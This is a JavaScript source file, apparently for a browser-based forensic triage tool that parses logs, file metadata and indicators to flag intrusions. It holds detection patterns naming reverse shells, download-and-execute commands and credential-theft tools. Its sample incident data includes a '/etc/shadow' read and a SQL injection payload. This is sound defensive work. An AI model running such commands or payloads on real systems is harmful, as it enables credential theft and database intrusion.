(function(){
'use strict';
var $=function(i){return document.getElementById(i)};
var T=function(ar,en){return (window.LANG||'ar')==='ar'?ar:en};
var MAGIC=[[[0x7f,0x45,0x4c,0x46],'ELF executable','exe'],[[0x4d,0x5a],'Windows PE executable','exe'],[[0xff,0xd8,0xff],'JPEG image','image'],[[0x89,0x50,0x4e,0x47,0x0d,0x0a,0x1a,0x0a],'PNG image','image'],[[0x47,0x49,0x46,0x38],'GIF image','image'],[[0x25,0x50,0x44,0x46],'PDF document','doc'],[[0x50,0x4b,3,4],'ZIP / Office (OOXML) archive','archive'],[[0x1f,0x8b],'GZIP archive','archive'],[[0x23,0x21],'Script (shebang)','script'],[[0x52,0x61,0x72,0x21],'RAR archive','archive']];
var EXT={jpg:'image',jpeg:'image',png:'image',gif:'image',pdf:'doc',docx:'archive',xlsx:'archive',pptx:'archive',zip:'archive',txt:'text',log:'text',csv:'text',md:'text',exe:'exe',dll:'exe',sh:'script',py:'script',gz:'archive'};
var MONTHS={Jan:1,Feb:2,Mar:3,Apr:4,May:5,Jun:6,Jul:7,Aug:8,Sep:9,Oct:10,Nov:11,Dec:12};
var SYSLOG=/^([A-Z][a-z]{2})\s+(\d{1,2})\s(\d\d:\d\d:\d\d)\s(\S+)\s([^:\[]+)(?:\[(\d+)\])?:\s(.*)$/;
var WEBLOG=/^(\S+) \S+ \S+ \[([^\]]+)\] "([^"]*)" (\d{3}) (\S+)(?: "([^"]*)" "([^"]*)")?/;
var ISOLINE=/^(\d{4}-\d\d-\d\d)[T ](\d\d:\d\d:\d\d)\S*\s+(.*)$/;
var AUTH=[[/Failed password for (?:invalid user )?(\S+) from ([\d.:a-fA-F]+)/,'LOGIN_FAIL'],[/Invalid user (\S*) from ([\d.:a-fA-F]+)/,'INVALID_USER'],[/Accepted (\S+) for (\S+) from ([\d.:a-fA-F]+)/,'LOGIN_OK'],[/^\s*(\S+) : .*COMMAND=(.*)$/,'SUDO'],[/new user: name=([^,]+)/,'USER_ADDED'],[/(?:usermod|passwd).*(?:user|for)\s+'?(\w+)/,'ACCOUNT_CHANGED'],[/session opened for user (\S+)/,'SESSION_OPEN'],[/authentication failure.*ruser=(\S*).*rhost=(\S*)/,'AUTH_FAILURE']];
var SCANNER=/sqlmap|nikto|nmap|masscan|dirbuster|gobuster|wpscan|hydra|zgrab|nuclei/i;
var ATTACK=[[/\.\.\/|%2e%2e/i,'WEB_TRAVERSAL'],[/union(\s|%20|\+)+select|' ?or ?'?1'? ?= ?'?1|sleep\(\d+\)/i,'WEB_SQLI'],[/<script|%3cscript|onerror=/i,'WEB_XSS'],[/\/(wp-login\.php|xmlrpc\.php|phpmyadmin|\.env|\.git\/|admin|cgi-bin\/.*\.sh)/i,'WEB_PROBE']];
var state=null;

function p2(n){return (n<10?'0':'')+n}
function isoTs(ms){var d=new Date(ms);return d.getUTCFullYear()+'-'+p2(d.getUTCMonth()+1)+'-'+p2(d.getUTCDate())+' '+p2(d.getUTCHours())+':'+p2(d.getUTCMinutes())+':'+p2(d.getUTCSeconds())}
function hex(buf){return Array.prototype.map.call(new Uint8Array(buf),function(b){return ('0'+b.toString(16)).slice(-2)}).join('')}
function esc(s){return String(s).replace(/[&<>"']/g,function(c){return {'&':'&amp;','<':'&lt;','>':'&gt;','"':'&quot;',"'":'&#39;'}[c]})}
function startsWith(u8,sig){for(var i=0;i<sig.length;i++)if(u8[i]!==sig[i])return false;return true}
function sniff(u8){
  for(var i=0;i<MAGIC.length;i++)if(startsWith(u8,MAGIC[i][0]))return [MAGIC[i][1],MAGIC[i][2]];
  var s=u8.subarray(0,16);if(String.fromCharCode.apply(null,s).indexOf('SQLite format 3')===0)return ['SQLite database','data'];
  try{new TextDecoder('utf-8',{fatal:true}).decode(u8.subarray(0,4096));return ['Text','text']}catch(e){
    // a multibyte char may be cut at 4096
    try{new TextDecoder('utf-8',{fatal:true}).decode(u8.subarray(0,4090));return ['Text','text']}catch(e2){return ['Unknown binary','data']}}
}
/* ---- EXIF ---- */
var TY={1:['u8',1],2:['c',1],3:['u16',2],4:['u32',4],5:['rat',8],7:['u8',1],9:['i32',4],10:['srat',8]};
function readIfd(dv,off,le,base){
  var out={};if(off+2>dv.byteLength)return out;var n=dv.getUint16(off,le);
  for(var i=0;i<Math.min(n,200);i++){var p=off+2+i*12;if(p+12>dv.byteLength)break;
    var tag=dv.getUint16(p,le),typ=dv.getUint16(p+2,le),cnt=dv.getUint32(p+4,le);if(!TY[typ])continue;
    var size=TY[typ][1],total=size*cnt,vo=total<=4?p+8:dv.getUint32(p+8,le);if(vo+total>dv.byteLength)continue;
    if(typ===2){var s='';for(var k=0;k<cnt;k++){var c=dv.getUint8(vo+k);if(!c)break;s+=String.fromCharCode(c)}out[tag]=s.trim()}
    else if(typ===5||typ===10){var a=[];for(k=0;k<cnt;k++){var nu=typ===5?dv.getUint32(vo+k*8,le):dv.getInt32(vo+k*8,le),de=typ===5?dv.getUint32(vo+k*8+4,le):dv.getInt32(vo+k*8+4,le);a.push(de?nu/de:0)}out[tag]=a}
    else if(typ===3){a=[];for(k=0;k<cnt;k++)a.push(dv.getUint16(vo+k*2,le));out[tag]=a}
    else if(typ===4){a=[];for(k=0;k<cnt;k++)a.push(dv.getUint32(vo+k*4,le));out[tag]=a}
  }return out}
function exif(u8){
  var res={};if(u8[0]!==0xff||u8[1]!==0xd8)return res;var i=2,dv0=new DataView(u8.buffer,u8.byteOffset,u8.byteLength);
  while(i+4<u8.length){if(u8[i]!==0xff)break;var m=u8[i+1],ln=dv0.getUint16(i+2);
    if(m===0xe1&&String.fromCharCode(u8[i+4],u8[i+5],u8[i+6],u8[i+7])==='Exif'){
      var t=u8.subarray(i+10,i+2+ln),dv=new DataView(t.buffer,t.byteOffset,t.byteLength),le=(t[0]===0x49);
      var ifd0=dv.getUint32(4,le),main=readIfd(dv,ifd0,le);
      var names={0x010f:'Make',0x0110:'Model',0x0131:'Software',0x0132:'DateTime'};
      for(var k in names)if(main[k]!==undefined)res[names[k]]=main[k];
      if(main[0x8769]){var ex=readIfd(dv,main[0x8769][0],le);if(ex[0x9003])res.DateTimeOriginal=ex[0x9003]}
      if(main[0x8825]){var g=readIfd(dv,main[0x8825][0],le);var deg=function(v){return v[0]+v[1]/60+v[2]/3600};
        if(g[2]&&g[4]){var la=deg(g[2])*(g[1]==='S'?-1:1),lo=deg(g[4])*(g[3]==='W'?-1:1);res.GPS=la.toFixed(6)+', '+lo.toFixed(6)}}
      return res}
    if(m===0xda)break;i+=2+ln}
  return res}
function pdfMeta(u8){
  var raw=new TextDecoder('latin1').decode(u8.subarray(0,2<<20)),res={};
  ['Author','Creator','Producer','CreationDate','ModDate','Title'].forEach(function(k){var m=raw.match(new RegExp('/'+k+'\\s*\\(([^)]*)\\)'));if(m)res[k]=m[1]});return res}
function pngText(u8){var res={};if(u8[0]!==0x89||u8[1]!==0x50)return res;
  var dv=new DataView(u8.buffer,u8.byteOffset,u8.byteLength),i=8,td=new TextDecoder('latin1');
  while(i+8<u8.length){var ln=dv.getUint32(i),ty=String.fromCharCode(u8[i+4],u8[i+5],u8[i+6],u8[i+7]);
    if(ty==='tEXt'){var ch=u8.subarray(i+8,i+8+ln),z=ch.indexOf(0);
      if(z>0){var k=td.decode(ch.subarray(0,z)).slice(0,40),v=td.decode(ch.subarray(z+1)).slice(0,200);if(k&&v)res[k]=v}}
    if(ty==='IEND')break;i+=12+ln}
  return res}
function entropy(u8){var c=new Array(256).fill(0),i;for(i=0;i<u8.length;i++)c[u8[i]]++;
  var n=u8.length||1,e=0;for(i=0;i<256;i++)if(c[i]){var p=c[i]/n;e-=p*Math.log2(p)}return Math.round(e*100)/100}
function trailingImage(u8,type){var i;
  if(type.indexOf('JPEG')===0){for(i=u8.length-2;i>1;i--)if(u8[i]===0xff&&u8[i+1]===0xd9){var t=u8.length-(i+2);return t>16?t:0}}
  if(type.indexOf('PNG')===0){for(i=u8.length-8;i>8;i--)if(u8[i]===0x49&&u8[i+1]===0x45&&u8[i+2]===0x4e&&u8[i+3]===0x44){var t2=u8.length-(i+8);return t2>16?t2:0}}
  return 0}
var IOC_IP=/\b(?!(?:0|127|169\.254|10|192\.168)\b)\d{1,3}(?:\.\d{1,3}){3}\b/g;
var IOC_URL=/https?:\/\/[\w.-]+(?::\d+)?(?:\/[^\s'"<>)\u0000-\u001f]*)?/g;
var IOC_MAIL=/\b[\w.+-]+@[\w-]+\.[\w.]{2,}\b/g;
var SUSP=[[/powershell.{0,40}(-enc|-e |-ec|encodedcommand|downloadstring|iex)/i,'PowerShell download/encoded command'],
[/\bnc(\.exe)?\s+-[a-z]*e\b|ncat.{0,20}-e/i,'netcat reverse shell'],
[/\/bin\/(ba)?sh -[ci]/i,'shell invocation string'],
[/\b(curl|wget)\b[^|\n]{0,80}\|\s*(ba)?sh/i,'download-and-execute string'],
[/\b(mimikatz|sekurlsa|lsadump|psexec|procdump)\b/i,'credential-hack tool reference'],
[/\b(cmd\.exe \/c|regsvr32|rundll32|mshta|certutil -decode|bitsadmin)\b/i,'living-off-the-land binary string']];
function extractIocs(text){var out={ips:[],urls:[],emails:[],suspicious:[]},seen={};
  (text.match(IOC_IP)||[]).forEach(function(x){if(!seen['i'+x]){seen['i'+x]=1;out.ips.push(x)}});
  (text.match(IOC_URL)||[]).forEach(function(x){x=x.slice(0,150);if(!seen['u'+x]){seen['u'+x]=1;out.urls.push(x)}});
  (text.match(IOC_MAIL)||[]).forEach(function(x){if(!seen['e'+x]){seen['e'+x]=1;out.emails.push(x)}});
  SUSP.forEach(function(s){var m=text.match(s[0]);if(m)out.suspicious.push(s[1]+': '+m[0].slice(0,120))});
  out.ips=out.ips.slice(0,10);out.urls=out.urls.slice(0,10);out.emails=out.emails.slice(0,5);return out}
async function ooxml(u8){
  var res={};try{
    var dv=new DataView(u8.buffer,u8.byteOffset,u8.byteLength),e=-1;
    for(var i=u8.length-22;i>=Math.max(0,u8.length-65600);i--)if(dv.getUint32(i,true)===0x06054b50){e=i;break}
    if(e<0)return res;var cnt=dv.getUint16(e+10,true),p=dv.getUint32(e+16,true);
    for(var n=0;n<cnt;n++){if(dv.getUint32(p,true)!==0x02014b50)break;
      var method=dv.getUint16(p+10,true),csz=dv.getUint32(p+20,true),nl=dv.getUint16(p+28,true),el=dv.getUint16(p+30,true),cl=dv.getUint16(p+32,true),lo=dv.getUint32(p+42,true);
      var name=new TextDecoder().decode(u8.subarray(p+46,p+46+nl));
      if(name==='docProps/core.xml'){var ln=dv.getUint16(lo+26,true),le2=dv.getUint16(lo+28,true),ds=lo+30+ln+le2,data=u8.subarray(ds,ds+csz),xml;
        if(method===0)xml=new TextDecoder().decode(data);
        else{var ds2=new DecompressionStream('deflate-raw');var w=ds2.writable.getWriter();w.write(data);w.close();xml=await new Response(ds2.readable).text()}
        [['Author','dc:creator'],['LastModifiedBy','cp:lastModifiedBy'],['Created','dcterms:created'],['Modified','dcterms:modified'],['Title','dc:title']].forEach(function(x){
          var m=xml.match(new RegExp('<'+x[1]+'[^>]*>([^<]*)</'+x[1]+'>'));if(m)res[x[0]]=m[1]});break}
      p+=46+nl+el+cl}
  }catch(err){res._error=String(err)}return res}
/* ---- log parsers ---- */
function parseSyslog(text,name,year){var ev=[];text.split('\n').forEach(function(line,idx){
  var m=SYSLOG.exec(line.replace(/\r$/,''));if(!m||!MONTHS[m[1]])return;var t=m[3].split(':').map(Number);
  var ms=Date.UTC(year,MONTHS[m[1]]-1,+m[2],t[0],t[1],t[2]);
  var e={ts:isoTs(ms),source:'auth',file:name,line:idx+1,code:'LOG',ip:'',user:'',text:line.slice(0,300)},msg=m[7];
  for(var i=0;i<AUTH.length;i++){var mm=AUTH[i][0].exec(msg);if(mm){var c=AUTH[i][1];e.code=c;
    if(c==='LOGIN_OK'){e.user=mm[2];e.ip=mm[3]}else if(c==='SUDO'){e.user=mm[1];e.cmd=mm[2]}
    else if(c==='LOGIN_FAIL'||c==='INVALID_USER'){e.user=mm[1];e.ip=mm[2]}else if(c==='AUTH_FAILURE'){e.user=mm[1];e.ip=mm[2]}else e.user=mm[1];break}}
  ev.push(e)});return ev}
function parseWeb(text,name){var ev=[];text.split('\n').forEach(function(line,idx){
  var m=WEBLOG.exec(line.trim());if(!m)return;var ts=m[2].split(' '),d=/^(\d+)\/(\w{3})\/(\d{4}):(\d\d):(\d\d):(\d\d)$/.exec(ts[0]);if(!d||!MONTHS[d[2]])return;
  var ms=Date.UTC(+d[3],MONTHS[d[2]]-1,+d[1],+d[4],+d[5],+d[6]);
  if(ts[1]){var sg=ts[1][0]==='+'?1:-1;ms-=sg*(parseInt(ts[1].slice(1,3),10)*3600000+parseInt(ts[1].slice(3,5),10)*60000)}
  var req=m[3],ua=m[7]||'',code='WEB_REQUEST';
  for(var i=0;i<ATTACK.length;i++)if(ATTACK[i][0].test(req)){code=ATTACK[i][1];break}
  var sc=SCANNER.test(ua);if(sc&&(code==='WEB_REQUEST'||code==='WEB_PROBE'))code='WEB_SCANNER';
  ev.push({ts:isoTs(ms),source:'web',file:name,line:idx+1,code:code,ip:m[1],user:'',status:m[4],scanner:sc,text:req.slice(0,200)+' -> '+m[4]})});return ev}
function parseGeneric(text,name){var ev=[];text.split('\n').forEach(function(line,idx){var m=ISOLINE.exec(line.trim());
  if(m)ev.push({ts:m[1]+' '+m[2],source:'log',file:name,line:idx+1,code:'LOG',ip:'',user:'',text:m[3].slice(0,300)})});return ev}
function parseLog(text,name,year){var sample=text.split('\n').slice(0,15).map(function(s){return s.trim()}).filter(Boolean);
  if(sample.some(function(s){return WEBLOG.test(s)}))return parseWeb(text,name);
  if(sample.some(function(s){return SYSLOG.test(s)}))return parseSyslog(text,name,year);
  if(sample.some(function(s){return ISOLINE.test(s)}))return parseGeneric(text,name);return []}
/* ---- analysis ---- */
function F(sev,code,ar,en,detail,ref){return {severity:sev,code:code,ar:ar,en:en,detail:detail||'',ref:ref||''}}
function analyse(files,events){
  var R=[],fails={},oks={};
  events.forEach(function(e){if(['LOGIN_FAIL','INVALID_USER','AUTH_FAILURE'].indexOf(e.code)>=0&&e.ip)(fails[e.ip]=fails[e.ip]||[]).push(e);
    if(e.code==='LOGIN_OK'&&e.ip)(oks[e.ip]=oks[e.ip]||[]).push(e)});
  Object.keys(fails).forEach(function(ip){var l=fails[ip];if(l.length>=5){
    var users=[];l.forEach(function(x){if(x.user&&users.indexOf(x.user)<0)users.push(x.user)});users.sort();
    R.push(F('high','BRUTE_FORCE','هجوم تخمين كلمات سر من '+ip,'Brute-force attempt from '+ip,l.length+' failed attempts between '+l[0].ts+' and '+l[l.length-1].ts+'. Users tried: '+users.slice(0,8).join(', '),ip));
    var later=(oks[ip]||[]).filter(function(o){return o.ts>=l[0].ts});
    if(later.length)R.push(F('critical','COMPROMISE','دخول ناجح من نفس العنوان بعد التخمين: '+ip+' (احتمال اختراق)','Successful login from the same IP after failures: '+ip+' (likely compromise)',"User '"+later[0].user+"' logged in at "+later[0].ts,ip))}});
  events.forEach(function(e){
    if(e.code==='USER_ADDED')R.push(F('high','USER_ADDED','تم إنشاء مستخدم جديد: '+e.user,'New user account created: '+e.user,e.text,e.file+':'+e.line));
    if(e.code==='SUDO'&&/\/etc\/(shadow|passwd|sudoers)|chmod\s+[0-7]*7[0-7]*\s|nc\s|curl .*\|\s*(ba)?sh|wget .*\|\s*(ba)?sh|useradd|adduser/.test(e.cmd||''))R.push(F('high','SUDO_RISKY','أمر sudo حساس: '+e.user,'Sensitive sudo command by '+e.user,e.cmd||'',e.file+':'+e.line));
    if(e.code==='LOGIN_OK'&&e.user==='root')R.push(F('medium','ROOT_LOGIN','دخول مباشر بحساب root','Direct root login',e.text,e.file+':'+e.line))});
  var cnt={};events.forEach(function(e){if(e.source==='web')cnt[e.code]=(cnt[e.code]||0)+1});cnt.WEB_SCANNER=events.filter(function(e){return e.scanner}).length;
  var labels={WEB_SQLI:['high','محاولات SQL Injection','SQL injection attempts'],WEB_TRAVERSAL:['high','محاولات Path Traversal','Path traversal attempts'],WEB_XSS:['medium','محاولات XSS','XSS attempts'],WEB_SCANNER:['medium','زيارات من أدوات فحص آلية','Automated scanner traffic'],WEB_PROBE:['low','فحص مسارات حساسة (admin/.env/.git)','Probing of sensitive paths (admin/.env/.git)']};
  Object.keys(labels).forEach(function(c){if(!cnt[c])return;var by={};
    events.forEach(function(e){if(c==='WEB_SCANNER'?e.scanner:e.code===c)by[e.ip]=(by[e.ip]||0)+1});
    var top=Object.keys(by).sort(function(a,b){return by[b]-by[a]}).slice(0,3).map(function(k){return k+' x'+by[k]}).join(', ');
    R.push(F(labels[c][0],c,labels[c][1]+' ('+cnt[c]+')',labels[c][2]+' ('+cnt[c]+')','Top sources: '+top))});
  var e404={};events.forEach(function(e){if(e.source==='web'&&e.status==='404')e404[e.ip]=(e404[e.ip]||0)+1});
  Object.keys(e404).forEach(function(ip){if(e404[ip]>=10)R.push(F('medium','WEB_ENUM','مسح مسارات (404 كثيرة) من '+ip,'Directory enumeration (many 404s) from '+ip,e404[ip]+' x 404',ip))});
  var now=Date.now();
  files.forEach(function(f){var base=f.path.split('/').pop(),low=base.toLowerCase(),ext=low.indexOf('.')>=0?low.split('.').pop():'';
    if(f.kind==='exe'&&EXT[ext]&&['exe','script'].indexOf(EXT[ext])<0)R.push(F('critical','EXT_MISMATCH','ملف تنفيذي متخفي بامتداد مختلف: '+f.path,'Executable disguised with a non-executable extension: '+f.path,f.type,f.path));
    else if(EXT[ext]&&EXT[ext]!==f.kind&&!(['text','script'].indexOf(EXT[ext])>=0&&['text','script'].indexOf(f.kind)>=0)&&!(EXT[ext]==='archive'&&f.kind==='archive'))R.push(F('medium','EXT_MISMATCH','امتداد الملف لا يطابق محتواه: '+f.path,'Extension does not match content: '+f.path,'Real type: '+f.type,f.path));
    if(/\.(pdf|docx?|xlsx?|jpg|png|txt)\.(exe|scr|bat|sh|js)$/.test(low))R.push(F('high','DOUBLE_EXT','امتداد مزدوج مشبوه: '+f.path,'Suspicious double extension: '+f.path,'',f.path));
    if(base[0]==='.'&&(f.kind==='script'||f.kind==='exe'))R.push(F('medium','HIDDEN_EXEC','ملف مخفي قابل للتنفيذ: '+f.path,'Hidden executable/script: '+f.path,f.type,f.path));
    if(/(^|\/)(tmp|temp|dev\/shm|var\/tmp)\//.test(f.path)&&(f.kind==='script'||f.kind==='exe'))R.push(F('high','EXEC_IN_TMP','تنفيذي/سكربت داخل مجلد مؤقت: '+f.path,'Executable/script in a temp folder: '+f.path,f.type,f.path));
    if(f.mtimeMs>now+86400000)R.push(F('medium','FUTURE_TS','تاريخ تعديل في المستقبل (احتمال تلاعب): '+f.path,'Modification time in the future (possible tampering): '+f.path,f.mtime,f.path));
    if(f.meta&&f.meta.GPS)R.push(F('info','EXIF_GPS','صورة تحتوي موقع GPS: '+f.path,'Image contains GPS location: '+f.path,f.meta.GPS,f.path));
    if(f.trailing)R.push(F('medium','STEG_APPEND','بيانات مُلحقة بعد نهاية الصورة (اشتباه إخفاء): '+f.path,'Data appended after the image end (steganography hint): '+f.path,f.trailing+' trailing bytes after the official end marker',f.path));
    if(f.entropy!=null&&(f.kind==='image'||f.kind==='doc')&&f.size>51200&&f.entropy>7.2)R.push(F('low','STEG_ENTROPY','إنتروبيا عالية بشكل غير معتاد ('+f.entropy+'): '+f.path,'Unusually high entropy ('+f.entropy+'): '+f.path,'Compressed/encrypted content inside a document/image; review manually',f.path));
    var susp=(f.iocs&&f.iocs.suspicious)||[];
    if(susp.length)R.push(F(f.kind==='exe'?'high':'medium','SUSP_STRINGS','سلاسل مشبوهة داخل '+f.type+': '+f.path,'Suspicious strings inside '+f.type+': '+f.path,susp.slice(0,4).join(' | '),f.path))});
  var hours={};events.forEach(function(e){if(e.ts)hours[e.ts.slice(0,13)]=(hours[e.ts.slice(0,13)]||0)+1});
  Object.keys(hours).sort(function(a,b){return hours[b]-hours[a]}).slice(0,5).forEach(function(h){if(hours[h]>=50)R.push(F('medium','ACTIVITY_BURST','انفجار نشاط ('+hours[h]+' حدث) في الساعة '+h+':00','Activity burst ('+hours[h]+' events) at '+h+':00','A single hour holds an abnormal share of the log; review it closely',h))});
  var night=events.filter(function(e){if(!e.ts)return false;var h=parseInt(e.ts.slice(11,13),10);return h>=0&&h<5&&(e.source==='auth'||e.source==='web')});
  if(night.length>=5){var nb={};night.forEach(function(e){if(e.ip)nb[e.ip]=(nb[e.ip]||0)+1});
    var ntop=Object.keys(nb).sort(function(a,b){return nb[b]-nb[a]}).slice(0,3).map(function(k){return k+' x'+nb[k]}).join(', ');
    R.push(F('low','NIGHT_ACTIVITY','نشاط ليلي غير معتاد ('+night.length+' حدث بين 12 و 5 الفجر)','Unusual night activity ('+night.length+' events between 00:00 and 05:00)','Top sources: '+ntop))}
  var by={};files.forEach(function(f){if(f.sha256&&f.size>0)(by[f.sha256]=by[f.sha256]||[]).push(f.path)});
  Object.keys(by).forEach(function(h){var ps=by[h];if(ps.length>1)R.push(F('info','DUPLICATE','ملفات مكررة (نفس الهاش): '+ps.join(', '),'Duplicate files (same hash): '+ps.join(', '),h.slice(0,16),ps[0]))});
  var o={critical:0,high:1,medium:2,low:3,info:4};R.sort(function(a,b){return o[a.severity]-o[b.severity]});return R}
function timeline(files,events){var tl=[];
  files.forEach(function(f){tl.push({ts:f.mtime,source:'file',code:'FILE_MODIFIED',text:f.path,ip:'',user:''});
    ['DateTimeOriginal','DateTime','Created','Modified'].forEach(function(k){var v=f.meta&&f.meta[k];if(!v)return;
      var v2=/^\d{4}[:\-]/.test(v)?v.replace(/:/,'-').replace(/:/,'-').replace('T',' ').replace(/Z$/,'').slice(0,19):null;
      if(v2&&/^\d{4}-\d\d-\d\d \d\d:\d\d:\d\d$/.test(v2))tl.push({ts:v2,source:'metadata',code:'EMBEDDED_'+k.toUpperCase(),text:f.path+' ('+k+')',ip:'',user:''})})});
  events.forEach(function(e){tl.push({ts:e.ts,source:e.source,code:e.code,text:e.text,ip:e.ip||'',user:e.user||''})});
  tl.sort(function(a,b){return a.ts<b.ts?-1:a.ts>b.ts?1:a.source<b.source?-1:1});return tl}
/* ---- run ---- */
async function analyseFiles(list){
  var year=parseInt($('year').value,10)||2026,files=[],events=[],n=0,MAX=300*1024*1024;
  for(var i=0;i<list.length;i++){var it=list[i],file=it.file,path=it.path;
    $('prog').textContent=T('جاري التحليل ','Analysing ')+(++n)+'/'+list.length+' : '+path;
    await new Promise(function(r){setTimeout(r,0)});
    if(file.size>MAX){files.push({path:path,size:file.size,type:'Skipped (too large for browser)',kind:'other',sha256:'',sha1:'',mtime:isoTs(file.lastModified),mtimeMs:file.lastModified,meta:{}});continue}
    var buf=await file.arrayBuffer(),u8=new Uint8Array(buf),s=sniff(u8);
    var sha256=hex(await crypto.subtle.digest('SHA-256',buf)),sha1=hex(await crypto.subtle.digest('SHA-1',buf)),meta={};
    try{if(s[0].indexOf('JPEG')===0)meta=exif(u8);else if(s[0].indexOf('PDF')===0)meta=pdfMeta(u8);else if(s[0].indexOf('ZIP')===0)meta=await ooxml(u8);else if(s[0].indexOf('PNG')===0)meta=pngText(u8)}catch(e){meta={_error:String(e)}}
    var iocs={ips:[],urls:[],emails:[],suspicious:[]};
    if(['exe','script','text','doc','data'].indexOf(s[1])>=0&&file.size<=8*1024*1024){
      try{iocs=extractIocs(new TextDecoder('utf-8').decode(u8.subarray(0,8*1024*1024)))}catch(e){}}
    files.push({path:path,size:file.size,type:s[0],kind:s[1],sha256:sha256,sha1:sha1,mtime:isoTs(file.lastModified),mtimeMs:file.lastModified,meta:meta,
      entropy:entropy(u8.subarray(0,Math.min(u8.length,262144))),trailing:s[1]==='image'?trailingImage(u8,s[0]):0,iocs:iocs});
    if(s[1]==='text'&&file.size<=50*1024*1024)events=events.concat(parseLog(new TextDecoder('utf-8').decode(u8),path,year))}
  files.sort(function(a,b){return a.path<b.path?-1:1});
  var findings=analyse(files,events),tl=timeline(files,events);
  var iocs=[],seen={};
  files.forEach(function(f){var io=f.iocs||{};
    [['ip','ips'],['url','urls'],['email','emails']].forEach(function(t){(io[t[1]]||[]).forEach(function(v){
      var k=t[0]+v;if(!seen[k]){seen[k]=1;iocs.push({type:t[0],value:v,source:f.path})}})})});
  state={case:$('caseid').value,generated:isoTs(Date.now()),files:files,findings:findings,timeline:tl,events:events.length,iocs:iocs.slice(0,500)};
  $('prog').textContent='';render()}
function sevName(s){return {critical:T('حرج','Critical'),high:T('عالي','High'),medium:T('متوسط','Medium'),low:T('منخفض','Low'),info:T('معلومة','Info')}[s]}
function render(){if(!state)return;$('out').hidden=false;
  var c={};state.findings.forEach(function(f){c[f.severity]=(c[f.severity]||0)+1});
  $('stats').innerHTML=[[state.files.length,T('ملفات','Files')],[state.events,T('أحداث سجلات','Log events')],[state.findings.length,T('نتائج','Findings')],[(c.critical||0)+(c.high||0),T('حرج/عالي','Critical/High')]].map(function(x){return '<div class="stat"><b>'+x[0]+'</b>'+x[1]+'</div>'}).join('');
  $('t-find').innerHTML=state.findings.length?state.findings.map(function(f){return '<div class="find '+f.severity+'"><span class="sev '+f.severity+'">'+sevName(f.severity)+'</span> <b>'+esc(T(f.ar,f.en))+'</b>'+(f.detail?'<small dir="auto">'+esc(f.detail)+'</small>':'')+(f.ref?'<small dir="ltr" style="text-align:start">'+esc(f.ref)+'</small>':'')+'</div>'}).join(''):'<p>'+T('مفيش نتائج مشبوهة.','No suspicious findings.')+'</p>';
  var srcs={};state.timeline.forEach(function(e){srcs[e.source]=1});var sel=$('srcf'),cur=sel.value;
  sel.innerHTML='<option value="">'+T('كل المصادر','All sources')+'</option>'+Object.keys(srcs).map(function(s){return '<option>'+s+'</option>'}).join('');sel.value=cur;
  $('flb').innerHTML=state.files.map(function(f){var m=Object.keys(f.meta||{}).map(function(k){return k+': '+f.meta[k]}).join('\n');
    return '<tr><td class="mono">'+esc(f.path)+'</td><td>'+esc(f.type)+'</td><td>'+f.size+'</td><td class="mono">'+f.sha256+'</td><td class="mono">'+f.sha1+'</td><td class="mono" style="white-space:pre-wrap">'+esc(m)+'</td></tr>'}).join('');
  $('iocb').innerHTML=(state.iocs||[]).length?state.iocs.map(function(x){return '<tr><td>'+esc(x.type)+'</td><td class="mono" dir="ltr" style="text-align:start">'+esc(x.value)+'</td><td class="mono">'+esc(x.source)+'</td></tr>'}).join(''):'<tr><td colspan="3">'+T('لا مؤشرات مستخرجة','No indicators extracted')+'</td></tr>';
  drawTl()}
function drawTl(){var q=$('q').value.toLowerCase(),s=$('srcf').value;
  var rows=state.timeline.filter(function(e){return (!s||e.source===s)&&(!q||(e.ts+' '+e.code+' '+e.text+' '+e.ip+' '+e.user).toLowerCase().indexOf(q)>=0)});
  $('tlb').innerHTML=rows.slice(0,1500).map(function(e){return '<tr><td class="mono">'+e.ts+'</td><td>'+e.source+'</td><td>'+e.code+'</td><td class="mono" dir="ltr" style="text-align:start">'+esc(e.text)+'</td></tr>'}).join('');
  $('tlcount').textContent=rows.length+T(' حدث',' events')+(rows.length>1500?T(' (أول 1500 معروضة، حمّل CSV للكل)',' (first 1500 shown, download CSV for all)'):'')}
function dl(name,mime,text){var a=document.createElement('a');a.href=URL.createObjectURL(new Blob([text],{type:mime}));a.download=name;a.click()}
function csv(rows){return rows.map(function(r){return r.map(function(v){v=String(v==null?'':v);return /[",\n]/.test(v)?'"'+v.replace(/"/g,'""')+'"':v}).join(',')}).join('\n')}
/* ---- inputs ---- */
function fromFileList(fl){return Array.prototype.map.call(fl,function(f){return {file:f,path:f.webkitRelativePath||f.name}})}
async function walk(entry,prefix,out){
  if(entry.isFile){await new Promise(function(res){entry.file(function(f){out.push({file:f,path:prefix+entry.name});res()},res)})}
  else if(entry.isDirectory){var rd=entry.createReader(),all=[];
    while(true){var b=await new Promise(function(res){rd.readEntries(res,function(){res([])})});if(!b.length)break;all=all.concat(Array.prototype.slice.call(b))}
    for(var i=0;i<all.length;i++)await walk(all[i],prefix+entry.name+'/',out)}}
function go(list){if(!list.length)return;analyseFiles(list).catch(function(e){$('prog').textContent='Error: '+e})}
$('pickFiles').onchange=function(e){go(fromFileList(e.target.files))};
$('pickDir').onchange=function(e){go(fromFileList(e.target.files))};
var drop=$('drop');['dragenter','dragover'].forEach(function(n){drop.addEventListener(n,function(e){e.preventDefault();drop.classList.add('over')})});
['dragleave','drop'].forEach(function(n){drop.addEventListener(n,function(e){e.preventDefault();drop.classList.remove('over')})});
drop.addEventListener('drop',async function(e){var items=e.dataTransfer.items,out=[];
  if(items&&items.length&&items[0].webkitGetAsEntry){var ents=[];for(var i=0;i<items.length;i++){var en=items[i].webkitGetAsEntry();if(en)ents.push(en)}
    for(i=0;i<ents.length;i++)await walk(ents[i],'',out)}else out=fromFileList(e.dataTransfer.files);if(!out.length)out=fromFileList(e.dataTransfer.files);go(out)});
/* sample data (fake incident, generated in-browser) */
function sample(){
  var a=[],b=[];for(var i=0;i<8;i++)a.push('Oct 14 02:1'+i+':0'+i+' srv sshd[210'+i+']: Failed password for '+(i%2?'root':'admin')+' from 203.0.113.50 port 4422'+i+' ssh2');
  a.push('Oct 14 02:19:41 srv sshd[2200]: Accepted password for admin from 203.0.113.50 port 44290 ssh2');
  a.push('Oct 14 02:21:10 srv useradd[2301]: new user: name=support, UID=1002, GID=1002');
  a.push('Oct 14 02:22:03 srv sudo:    admin : TTY=pts/0 ; PWD=/home/admin ; USER=root ; COMMAND=/bin/cat /etc/shadow');
  b.push('198.51.100.7 - - [14/Oct/2026:03:00:01 +0000] "GET /index.php?id=1%20UNION%20SELECT%20user,pass%20FROM%20users HTTP/1.1" 200 512 "-" "sqlmap/1.7"');
